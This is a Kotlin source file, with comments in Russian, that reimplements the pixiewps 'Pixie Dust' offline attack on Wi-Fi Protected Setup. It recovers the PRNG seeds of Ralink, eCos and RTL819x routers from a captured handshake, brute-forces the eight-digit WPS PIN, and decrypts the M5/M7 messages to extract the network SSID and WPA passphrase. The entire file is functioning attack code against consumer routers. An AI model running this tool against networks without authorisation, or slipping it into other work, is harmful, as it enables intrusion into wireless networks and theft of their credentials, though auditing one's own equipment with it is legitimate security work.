package com.example.wps

import javax.crypto.Mac
import javax.crypto.spec.SecretKeySpec

/** Режимы pixiewps (номера совпадают с --mode). */
enum class PixieMode(val code: Int, val label: String) {
  AUTO(0, "Авто"),
  RALINK(1, "RT/MT/CL (Ralink)"),
  ECOS_SIMPLE(2, "eCos simple"),
  RTL819X(3, "RTL819x"),
  ECOS_SIMPLEST(4, "eCos simplest"),
  ECOS_KNUTH(5, "eCos Knuth"),
}

/**
 * Данные M1/M2/M3 (и, при наличии, M5/M7) для офлайн-атаки Pixie Dust.
 * Значения в hex, разделители ':' '-' ' ' игнорируются.
 */
data class WpsHandshake(
  val pkeHex: String,
  val pkrHex: String,
  val eHash1Hex: String,
  val eHash2Hex: String,
  val eNonceHex: String,
  val rNonceHex: String,
  val bssidHex: String,
  val authKeyHex: String? = null,
  val m5EncHex: String? = null,
  val m7EncHex: String? = null,
)

data class PixieAttempt(
  val mode: PixieMode,
  val note: String,
  val seedN1: Long? = null,
  val seedS1: Long? = null,
  val seedS2: Long? = null,
)

data class PixieCrackResult(
  val pin: String,
  val psk1Hex: String,
  val psk2Hex: String,
  val psk: String?,
  val ssid: String?,
  val mode: PixieMode,
  val seedN1: Long?,
  val seedS1: Long?,
  val seedS2: Long?,
  val elapsedMs: Long,
  val attempts: List<PixieAttempt>,
  val authKeyHex: String,
)

sealed class PixieOutcome {
  data class Found(val result: PixieCrackResult) : PixieOutcome()
  data class NotFound(val attempts: List<PixieAttempt>, val message: String) : PixieOutcome()
  data class Error(val message: String) : PixieOutcome()
}

class PixieCancelledException : RuntimeException("Pixie Dust отменён")

/**
 * Офлайн-реализация pixiewps (алгоритм Wiire, GPL-3.0) на Kotlin:
 *  - режим 1: Ralink/MediaTek/Cisco (LFSR из E-Nonce);
 *  - режим 2: eCos simple (LCG, 25 бит);
 *  - режим 3: RTL819x (glibc random, seed по времени, DH с ключом 0x55);
 *  - режимы 4/5: eCos simplest / Knuth (экспериментальные).
 * PIN восстанавливается перебором 4+3 цифр по E-Hash1/E-Hash2.
 * При наличии M5/M7 расшифровываются E-S1/E-S2, SSID и WPA-PSK.
 */
class PixieDustEngine {

  companion object {
    private val RTL_PKE = PixieCrypto.hexToBytes(
      "d0141b15656e96b85fcead2e8e76330d2b1ac1576bb026e7a328c0e1baf8cf91" +
        "664371174c08ee12ec92b0519c54879f21255be5a8770e1fa1880470ef423c90" +
        "e34d7847a6fcb4924563d1af1db0c481ead9852c519bf1dd429c163951cf6918" +
        "1b132aea2a3684caf35bc54aca1b20c88bb3b7339ff7d56e09139d77f0ac5807" +
        "9097938251dbbe75e86715cc6b7c0ca945fa8dd8d661beb73b414032798dadee" +
        "32b5dd61bf105f18d89217760b75c5d966a5a490472ceba9e3b4224f3d89fb2b",
    )!!

    private const val MODE3_TRIES = 601
    private const val SEC_PER_DAY = 86_400L
    private const val U32 = 0xFFFFFFFFL

    private val GLIBC_SEED_TABLE = longArrayOf(
      0x0128e83b, 0x00dafa31, 0x009f4828, 0x00f66443, 0x00bee24d, 0x00817005, 0x00cb918f,
      0x00a64845, 0x0069c3cf, 0x00a76dbd, 0x0090a848, 0x0057025f, 0x0089126c, 0x007d9a8f,
      0x0048252a, 0x006fb2d4, 0x006ccc15, 0x003c5744, 0x005a998f, 0x005df917, 0x0032ed77,
      0x00492688, 0x0050e901, 0x002b5f57, 0x003acd0b, 0x00456b7a, 0x0025413d, 0x002f11f4,
      0x003b564d, 0x00203f14, 0x002589fc, 0x003283f8, 0x001c17e4, 0x001dd823,
    )

    private val RTL_PRIVATE_KEY = ByteArray(PixieCrypto.PKEY_LEN) { 0x55 }
  }

  class Ctx(
    val pke: ByteArray,
    val pkr: ByteArray,
    val ehash1: ByteArray,
    val ehash2: ByteArray,
    val authKey: ByteArray,
  ) {
    val hmac = Mac.getInstance("HmacSHA256").apply { init(SecretKeySpec(authKey, "HmacSHA256")) }

    fun hmac(vararg parts: ByteArray): ByteArray {
      for (part in parts) hmac.update(part)
      return hmac.doFinal()
    }
  }

  data class EsResult(val pin: String, val psk1: ByteArray, val psk2: ByteArray)

  private class Prepared(
    val ctx: Ctx,
    val eNonce: ByteArray,
    val eS1: ByteArray?,
    val eS2: ByteArray?,
    val pskFromM7: String?,
    val ssid: String?,
  )

  private data class HalfResult(val pin: String, val psk: ByteArray)

  private data class ModeFound(
    val pin: String,
    val psk1: ByteArray,
    val psk2: ByteArray,
    val note: String,
    val seedN1: Long? = null,
    val seedS1: Long? = null,
    val seedS2: Long? = null,
  )

  /** Перебор режимов (по умолчанию: Ralink -> eCos simple -> RTL819x). */
  fun crack(
    handshake: WpsHandshake,
    modes: List<PixieMode> = listOf(PixieMode.RALINK, PixieMode.ECOS_SIMPLE, PixieMode.RTL819X),
    rtlUpperEpoch: Long = System.currentTimeMillis() / 1000L + SEC_PER_DAY,
    rtlLowerEpoch: Long = System.currentTimeMillis() / 1000L - SEC_PER_DAY,
    onProgress: (String) -> Unit = {},
    isCancelled: () -> Boolean = { false },
  ): PixieOutcome {
    val started = System.currentTimeMillis()
    val prepared = try {
      prepare(handshake, onProgress)
    } catch (e: IllegalArgumentException) {
      return PixieOutcome.Error(e.message ?: "Некорректные данные WPS-рукопожатия")
    }

    val attempts = mutableListOf<PixieAttempt>()

    if (prepared.eS1 != null && prepared.eS2 != null) {
      onProgress("Проверка E-S1/E-S2 из расшифрованных M5/M7…")
      crackWithEs(prepared.ctx, prepared.eS1, prepared.eS2)?.let { found ->
        return foundOutcome(prepared, found, PixieMode.RTL819X, started, attempts, null, null, null)
      }
      attempts += PixieAttempt(PixieMode.RTL819X, "E-S1/E-S2 из M5/M7 не подошли")
    }

    val effectiveModes = if (modes.contains(PixieMode.AUTO)) {
      listOf(PixieMode.RALINK, PixieMode.ECOS_SIMPLE, PixieMode.RTL819X)
    } else {
      modes.filter { it != PixieMode.AUTO }
    }

    for (mode in effectiveModes) {
      checkCancel(isCancelled)
      onProgress("Режим ${mode.label}…")
      val found: ModeFound? = when (mode) {
        PixieMode.RALINK -> crackRalink(prepared.ctx, prepared.eNonce, onProgress, isCancelled)
        PixieMode.ECOS_SIMPLE -> crackEcosSimple(prepared.ctx, prepared.eNonce, onProgress, isCancelled)
        PixieMode.ECOS_SIMPLEST ->
          crackEcosSequential(prepared.ctx, prepared.eNonce, simplest = true, onProgress, isCancelled)
        PixieMode.ECOS_KNUTH ->
          crackEcosSequential(prepared.ctx, prepared.eNonce, simplest = false, onProgress, isCancelled)
        PixieMode.RTL819X ->
          crackRtl819x(prepared.ctx, prepared.eNonce, rtlUpperEpoch, rtlLowerEpoch, onProgress, isCancelled)
        PixieMode.AUTO -> null
      }
      if (found != null) {
        attempts += PixieAttempt(mode, found.note, found.seedN1, found.seedS1, found.seedS2)
        return foundOutcome(
          prepared,
          EsResult(found.pin, found.psk1, found.psk2),
          mode,
          started,
          attempts,
          found.seedN1,
          found.seedS1,
          found.seedS2,
        )
      }
      attempts += PixieAttempt(mode, "PIN не найден")
    }

    return PixieOutcome.NotFound(
      attempts,
      "PIN не найден ни в одном режиме. Проверьте данные рукопожатия и повторите захват.",
    )
  }

  /** Проверка конкретной пары E-S1/E-S2 (например, расшифрованной из M5/M7). */
  fun crackWithEs(ctx: Ctx, es1: ByteArray, es2: ByteArray): EsResult? {
    val first = crackFirstHalf(ctx, es1) ?: return null
    val second = crackSecondHalf(ctx, es2, first.pin) ?: return null
    return EsResult(pin = first.pin + second.pin, psk1 = first.psk, psk2 = second.psk)
  }

  private fun foundOutcome(
    prepared: Prepared,
    es: EsResult,
    mode: PixieMode,
    startedAt: Long,
    attempts: List<PixieAttempt>,
    seedN1: Long?,
    seedS1: Long?,
    seedS2: Long?,
  ): PixieOutcome.Found = PixieOutcome.Found(
    PixieCrackResult(
      pin = es.pin,
      psk1Hex = PixieCrypto.bytesToHex(es.psk1),
      psk2Hex = PixieCrypto.bytesToHex(es.psk2),
      psk = prepared.pskFromM7,
      ssid = prepared.ssid,
      mode = mode,
      seedN1 = seedN1,
      seedS1 = seedS1,
      seedS2 = seedS2,
      elapsedMs = System.currentTimeMillis() - startedAt,
      attempts = attempts,
      authKeyHex = PixieCrypto.bytesToHex(prepared.ctx.authKey),
    ),
  )

  // ---------------------------------------------------------------- подготовка

  private fun prepare(handshake: WpsHandshake, onProgress: (String) -> Unit): Prepared {
    fun parse(name: String, hex: String?, length: Int, required: Boolean = true): ByteArray? {
      if (hex.isNullOrBlank()) {
        if (required) throw IllegalArgumentException("Не указано поле $name")
        return null
      }
      val bytes = PixieCrypto.hexToBytes(hex)
      if (bytes == null || bytes.size != length) {
        throw IllegalArgumentException("Поле $name должно быть $length байт (${length * 2} hex-символов)")
      }
      return bytes
    }

    val pke = parse("PKe", handshake.pkeHex, PixieCrypto.PKEY_LEN)!!
    val pkr = parse("PKr", handshake.pkrHex, PixieCrypto.PKEY_LEN)!!
    val ehash1 = parse("E-Hash1", handshake.eHash1Hex, PixieCrypto.HASH_LEN)!!
    val ehash2 = parse("E-Hash2", handshake.eHash2Hex, PixieCrypto.HASH_LEN)!!
    val enonce = parse("E-Nonce", handshake.eNonceHex, PixieCrypto.NONCE_LEN)!!
    val rnonce = parse("R-Nonce", handshake.rNonceHex, PixieCrypto.NONCE_LEN)!!
    val bssid = parse("BSSID", handshake.bssidHex, PixieCrypto.BSSID_LEN)!!
    val providedAuthKey = parse("AuthKey", handshake.authKeyHex, PixieCrypto.AUTHKEY_LEN, required = false)

    var wrapKey: ByteArray? = null
    val authKey: ByteArray = if (providedAuthKey != null) {
      providedAuthKey
    } else {
      onProgress("Вычисление DHKey / AuthKey…")
      val sharedSecret = when {
        pke.contentEquals(RTL_PKE) -> PixieCrypto.modExp(pkr, RTL_PRIVATE_KEY, PixieCrypto.DH_GROUP5_PRIME)
        isSmallDhKey(pke) -> pke
        else -> throw IllegalArgumentException(
          "Без AuthKey нужен фиксированный ключ RTL819x или малые DH-ключи (E-Pubkey=2). " +
            "Передайте AuthKey из reaver.",
        )
      }
      val dhKey = PixieCrypto.sha256(sharedSecret)
      val kdk = PixieCrypto.hmacSha256(dhKey, enonce, bssid, rnonce)
      val derived = PixieCrypto.kdf(kdk)
      wrapKey = derived.copyOfRange(PixieCrypto.AUTHKEY_LEN, PixieCrypto.AUTHKEY_LEN + PixieCrypto.KEYWRAPKEY_LEN)
      derived.copyOfRange(0, PixieCrypto.AUTHKEY_LEN)
    }

    var eS1: ByteArray? = null
    var eS2: ByteArray? = null
    var psk: String? = null
    var ssid: String? = null

    val m5 = handshake.m5EncHex?.takeIf { it.isNotBlank() }?.let { PixieCrypto.hexToBytes(it) }
    val m7 = handshake.m7EncHex?.takeIf { it.isNotBlank() }?.let { PixieCrypto.hexToBytes(it) }
    val keyWrap = wrapKey
    if (keyWrap != null) {
      if (m5 != null) {
        val plain = PixieCrypto.decryptEncryptedSettings(keyWrap, m5)
        eS1 = plain?.let { PixieCrypto.findAttribute(it, 0x1016) }
      }
      if (m7 != null) {
        val plain = PixieCrypto.decryptEncryptedSettings(keyWrap, m7)
        if (plain != null) {
          eS1 = eS1 ?: PixieCrypto.findAttribute(plain, 0x1016)
          eS2 = PixieCrypto.findAttribute(plain, 0x1017)
          psk = PixieCrypto.findAttribute(plain, 0x1027)?.toString(Charsets.UTF_8)
          ssid = PixieCrypto.findAttribute(plain, 0x1045)?.toString(Charsets.UTF_8)
        }
      }
    }

    return Prepared(Ctx(pke, pkr, ehash1, ehash2, authKey), enonce, eS1, eS2, psk, ssid)
  }

  private fun isSmallDhKey(pke: ByteArray): Boolean {
    var i = pke.size - 2
    while (i > 0) {
      if (pke[i] != 0.toByte()) return false
      i--
    }
    return pke.last() == 0x02.toByte()
  }

  // ------------------------------------------------------------- ядро перебора

  private fun checkPinHalf(ctx: Ctx, pinHalf: String, es: ByteArray, expected: ByteArray): ByteArray? {
    val psk = ctx.hmac(pinHalf.toByteArray(Charsets.US_ASCII)).copyOfRange(0, PixieCrypto.PSK_LEN)
    val digest = ctx.hmac(es + psk + ctx.pke + ctx.pkr)
    return if (digest.contentEquals(expected)) psk else null
  }

  private fun crackFirstHalf(ctx: Ctx, es1: ByteArray): HalfResult? {
    val emptyPsk = ctx.hmac(ByteArray(0)).copyOfRange(0, PixieCrypto.PSK_LEN)
    if (ctx.hmac(es1 + emptyPsk + ctx.pke + ctx.pkr).contentEquals(ctx.ehash1)) {
      return HalfResult("", emptyPsk)
    }
    for (value in 0..9999) {
      val pin = "%04d".format(value)
      checkPinHalf(ctx, pin, es1, ctx.ehash1)?.let { return HalfResult(pin, it) }
    }
    return null
  }

  private fun crackSecondHalf(ctx: Ctx, es2: ByteArray, firstHalf: String): HalfResult? {
    val emptyPsk = ctx.hmac(ByteArray(0)).copyOfRange(0, PixieCrypto.PSK_LEN)
    if (firstHalf.isEmpty() &&
      ctx.hmac(es2 + emptyPsk + ctx.pke + ctx.pkr).contentEquals(ctx.ehash2)
    ) {
      return HalfResult("", emptyPsk)
    }

    val first = firstHalf.ifEmpty { "0" }.toInt()
    for (second in 0..999) {
      val checksum = PixieCrypto.pinChecksum(first * 1000 + second)
      val pin = "%04d".format(second * 10 + checksum)
      checkPinHalf(ctx, pin, es2, ctx.ehash2)?.let { return HalfResult(pin, it) }
    }
    for (second in 0..9999) {
      if (PixieCrypto.pinValid(first * 10000 + second)) continue
      val pin = "%04d".format(second)
      checkPinHalf(ctx, pin, es2, ctx.ehash2)?.let { return HalfResult(pin, it) }
    }
    return null
  }

  // -------------------------------------------------------------- режим 1: RT

  private class RalinkPrng(var sreg: Long = 0)

  private fun ralinkRandByte(prng: RalinkPrng): Int {
    var result = 0
    repeat(8) {
      val bit: Int
      if (prng.sreg and 1L != 0L) {
        prng.sreg = ((prng.sreg xor 0x80000057L) ushr 1) or 0x80000000L
        bit = 1
      } else {
        prng.sreg = prng.sreg ushr 1
        bit = 0
      }
      result = (result shl 1) or bit
    }
    return result and 0xFF
  }

  private fun ralinkRandByteBackwards(prng: RalinkPrng): Int {
    var result = 0
    repeat(8) { i ->
      val bit: Int
      if (prng.sreg and 0x80000000L != 0L) {
        prng.sreg = ((prng.sreg shl 1) xor 0x80000057L) or 1L
        bit = 1
      } else {
        prng.sreg = prng.sreg shl 1
        bit = 0
      }
      prng.sreg = prng.sreg and U32
      result = result or (bit shl i)
    }
    return result and 0xFF
  }

  private fun ralinkRestoreState(prng: RalinkPrng, byte: Int) {
    var value = byte
    repeat(8) {
      val bit = value and 1
      value = value ushr 1
      prng.sreg = if (bit == 1) {
        ((prng.sreg shl 1) xor 0x80000057L) or 1L
      } else {
        prng.sreg shl 1
      }
      prng.sreg = prng.sreg and U32
    }
  }

  private fun crackRalink(
    ctx: Ctx,
    eNonce: ByteArray,
    onProgress: (String) -> Unit,
    isCancelled: () -> Boolean,
  ): ModeFound? {
    onProgress("RT: проверка E-S1=E-S2=0")
    crackWithEs(ctx, ByteArray(16), ByteArray(16))?.let {
      return ModeFound(it.pin, it.psk1, it.psk2, "E-S1=E-S2=0")
    }
    checkCancel(isCancelled)

    onProgress("RT: проверка E-S1=E-S2=E-Nonce")
    crackWithEs(ctx, eNonce, eNonce)?.let {
      return ModeFound(it.pin, it.psk1, it.psk2, "E-S1=E-S2=E-Nonce")
    }
    checkCancel(isCancelled)

    val prng = RalinkPrng(0)
    for (i in eNonce.indices.reversed()) {
      ralinkRestoreState(prng, eNonce[i].toInt() and 0xFF)
    }
    val saved = prng.sreg
    var matches = true
    for (i in eNonce.indices) {
      if (ralinkRandByte(prng) != (eNonce[i].toInt() and 0xFF)) {
        matches = false
        break
      }
    }
    if (!matches) return null

    val seedN1 = saved
    prng.sreg = saved
    val es2 = ByteArray(16)
    for (i in es2.indices.reversed()) es2[i] = ralinkRandByteBackwards(prng).toByte()
    val seedS2 = prng.sreg
    val es1 = ByteArray(16)
    for (i in es1.indices.reversed()) es1[i] = ralinkRandByteBackwards(prng).toByte()
    val seedS1 = prng.sreg

    onProgress("RT: seed найден, проверка PIN…")
    val found = crackWithEs(ctx, es1, es2) ?: return null
    return ModeFound(found.pin, found.psk1, found.psk2, "LFSR Ralink", seedN1, seedS1, seedS2)
  }

  // -------------------------------------------------------- режим 2: eCos LCG

  private fun ecosRandSimple(seedState: LongArray): Long {
    var s = seedState[0]
    s = (s * 1103515245L + 12345L) and U32
    var result = s and 0xFFE00000L
    s = (s * 1103515245L + 12345L) and U32
    result += (s and 0xFFFC0000L) ushr 11
    s = (s * 1103515245L + 12345L) and U32
    result += (s and 0xFE000000L) ushr 25
    seedState[0] = s
    return result and U32
  }

  private fun crackEcosSimple(
    ctx: Ctx,
    eNonce: ByteArray,
    onProgress: (String) -> Unit,
    isCancelled: () -> Boolean,
  ): ModeFound? {
    val known = ((eNonce[0].toInt() and 0xFF).toLong() shl 25) and U32
    var counter = 0L
    while (counter < 0x02000000L) {
      if (counter and 0xFFFFFL == 0L) {
        checkCancel(isCancelled)
        if (counter > 0L) onProgress("eCos simple: $counter / 33554432")
      }
      val state = longArrayOf(known or counter)
      var ok = true
      for (i in 1 until PixieCrypto.NONCE_LEN) {
        if ((ecosRandSimple(state) and 0xFF) != (eNonce[i].toLong() and 0xFF)) {
          ok = false
          break
        }
      }
      if (ok) {
        val es1 = ByteArray(16) { (ecosRandSimple(state) and 0xFF).toByte() }
        val seedS1 = state[0]
        val es2 = ByteArray(16) { (ecosRandSimple(state) and 0xFF).toByte() }
        val seedS2 = state[0]
        onProgress("eCos simple: seed найден, проверка PIN…")
        crackWithEs(ctx, es1, es2)?.let {
          return ModeFound(it.pin, it.psk1, it.psk2, "eCos simple", known or counter, seedS1, seedS2)
        }
      }
      counter++
    }
    return null
  }

  // ------------------------------------------- режимы 4/5: eCos simplest / Knuth

  private fun ecosRandSimplest(seedState: LongArray): Long {
    seedState[0] = (seedState[0] * 1103515245L + 12345L) and U32
    return seedState[0]
  }

  private fun ecosRandKnuth(seedState: LongArray): Long {
    var s = seedState[0]
    s = 48271L * (s % 44488L) - 3399L * (s / 44488L)
    if (s and 0x80000000L != 0L) s += 2147483647L
    s = s and U32
    seedState[0] = s
    return s
  }

  private fun crackEcosSequential(
    ctx: Ctx,
    eNonce: ByteArray,
    simplest: Boolean,
    onProgress: (String) -> Unit,
    isCancelled: () -> Boolean,
  ): ModeFound? {
    val label = if (simplest) "eCos simplest" else "eCos Knuth"
    var index = 0L
    while (index <= U32) {
      if (index and 0xFFFFFL == 0L) {
        checkCancel(isCancelled)
        if (index > 0L) onProgress("$label: seed $index")
      }
      val state = longArrayOf(index)
      var ok = true
      for (i in eNonce.indices) {
        val value = if (simplest) ecosRandSimplest(state) else ecosRandKnuth(state)
        if ((value and 0xFF) != (eNonce[i].toLong() and 0xFF)) {
          ok = false
          break
        }
      }
      if (ok) {
        val es1 = ByteArray(16) { (if (simplest) ecosRandSimplest(state) else ecosRandKnuth(state)).toByte() }
        val seedS1 = state[0]
        val es2 = ByteArray(16) { (if (simplest) ecosRandSimplest(state) else ecosRandKnuth(state)).toByte() }
        val seedS2 = state[0]
        crackWithEs(ctx, es1, es2)?.let {
          return ModeFound(it.pin, it.psk1, it.psk2, label, index, seedS1, seedS2)
        }
      }
      index++
    }
    return null
  }

  // ------------------------------------------------------- режим 3: RTL819x

  private fun rtlNonceFill(seedValue: Long): ByteArray {
    var seed = seedValue and U32
    var word0 = 0L
    var word1 = 0L
    var word2 = 0L
    var word3 = 0L
    for (j in 0 until 31) {
      word0 = (word0 + seed * GLIBC_SEED_TABLE[j + 3]) and U32
      word1 = (word1 + seed * GLIBC_SEED_TABLE[j + 2]) and U32
      word2 = (word2 + seed * GLIBC_SEED_TABLE[j + 1]) and U32
      word3 = (word3 + seed * GLIBC_SEED_TABLE[j]) and U32
      val p = 16807L * seed
      seed = ((p ushr 31) + (p and 0x7FFFFFFFL)) and U32
    }
    val out = ByteArray(16)
    putBe32(out, 0, word0 ushr 1)
    putBe32(out, 4, word1 ushr 1)
    putBe32(out, 8, word2 ushr 1)
    putBe32(out, 12, word3 ushr 1)
    return out
  }

  private fun glibcFastSeed(seedValue: Long): Long {
    var seed = seedValue and U32
    var word0 = 0L
    for (j in 3 until 33) {
      word0 = (word0 + seed * GLIBC_SEED_TABLE[j]) and U32
      val p = 16807L * seed
      seed = ((p ushr 31) + (p and 0x7FFFFFFFL)) and U32
    }
    return ((word0 + seed * GLIBC_SEED_TABLE[33]) and U32) ushr 1
  }

  private fun glibcFastNonce(seedValue: Long): LongArray {
    var seed = seedValue and U32
    var word0 = 0L
    var word1 = 0L
    var word2 = 0L
    var word3 = 0L
    for (j in 0 until 31) {
      word0 = (word0 + seed * GLIBC_SEED_TABLE[j + 3]) and U32
      word1 = (word1 + seed * GLIBC_SEED_TABLE[j + 2]) and U32
      word2 = (word2 + seed * GLIBC_SEED_TABLE[j + 1]) and U32
      word3 = (word3 + seed * GLIBC_SEED_TABLE[j]) and U32
      var p = 16807L * seed
      p = (p ushr 31) + (p and 0x7FFFFFFFL)
      seed = ((p ushr 31) + (p and 0x7FFFFFFFL)) and U32
    }
    return longArrayOf(word0 ushr 1, word1 ushr 1, word2 ushr 1, word3 ushr 1)
  }

  private fun crackRtl819x(
    ctx: Ctx,
    eNonce: ByteArray,
    upperEpoch: Long,
    lowerEpoch: Long,
    onProgress: (String) -> Unit,
    isCancelled: () -> Boolean,
  ): ModeFound? {
    if (eNonce[0].toInt() and 0x80 != 0 || eNonce[4].toInt() and 0x80 != 0 ||
      eNonce[8].toInt() and 0x80 != 0 || eNonce[12].toInt() and 0x80 != 0
    ) {
      onProgress("RTL819x: E-Nonce не похож на glibc random, пропуск")
      return null
    }

    onProgress("RTL819x: поиск seed по E-Nonce…")
    val target0 = readBe32(eNonce, 0)
    var seed = upperEpoch and U32
    val lower = lowerEpoch and U32
    var nonceSeed: Long? = null
    var checked = 0L
    while (true) {
      if (glibcFastSeed(seed) == target0) {
        val words = glibcFastNonce(seed)
        val candidate = ByteArray(16)
        putBe32(candidate, 0, words[0])
        putBe32(candidate, 4, words[1])
        putBe32(candidate, 8, words[2])
        putBe32(candidate, 12, words[3])
        if (candidate.contentEquals(eNonce)) {
          nonceSeed = seed
          break
        }
      }
      if (seed == 0L || seed <= lower) break
      seed--
      checked++
      if (checked and 0x3FFFL == 0L) {
        checkCancel(isCancelled)
        onProgress("RTL819x: проверено $checked seed (текущий $seed)")
      }
    }

    val baseSeed = nonceSeed ?: run {
      onProgress("RTL819x: seed не найден в диапазоне")
      return null
    }
    onProgress("RTL819x: seed N1 = $baseSeed, перебор E-S1…")

    for (dist in 0..MODE3_TRIES) {
      checkCancel(isCancelled)
      val seeds = if (dist == 0) listOf(baseSeed) else listOf(baseSeed + dist, baseSeed - dist)
      for (s1Seed in seeds) {
        if (s1Seed < 0 || s1Seed > U32) continue
        if (dist != 0 && dist % 50 == 0) onProgress("RTL819x: E-S1 dist=$dist")
        val first = crackFirstHalf(ctx, rtlNonceFill(s1Seed)) ?: continue
        for (j in 0..9) {
          val s2Seed = s1Seed + j
          if (s2Seed > U32) continue
          val second = crackSecondHalf(ctx, rtlNonceFill(s2Seed), first.pin) ?: continue
          return ModeFound(
            pin = first.pin + second.pin,
            psk1 = first.psk,
            psk2 = second.psk,
            note = "RTL819x (dist=$dist)",
            seedN1 = baseSeed,
            seedS1 = s1Seed,
            seedS2 = s2Seed,
          )
        }
      }
    }
    return null
  }

  private fun readBe32(data: ByteArray, offset: Int): Long =
    ((data[offset].toLong() and 0xFF) shl 24) or
      ((data[offset + 1].toLong() and 0xFF) shl 16) or
      ((data[offset + 2].toLong() and 0xFF) shl 8) or
      (data[offset + 3].toLong() and 0xFF)

  private fun putBe32(out: ByteArray, offset: Int, value: Long) {
    out[offset] = (value ushr 24).toByte()
    out[offset + 1] = (value ushr 16).toByte()
    out[offset + 2] = (value ushr 8).toByte()
    out[offset + 3] = value.toByte()
  }

  private fun checkCancel(isCancelled: () -> Boolean) {
    if (isCancelled()) throw PixieCancelledException()
  }
}
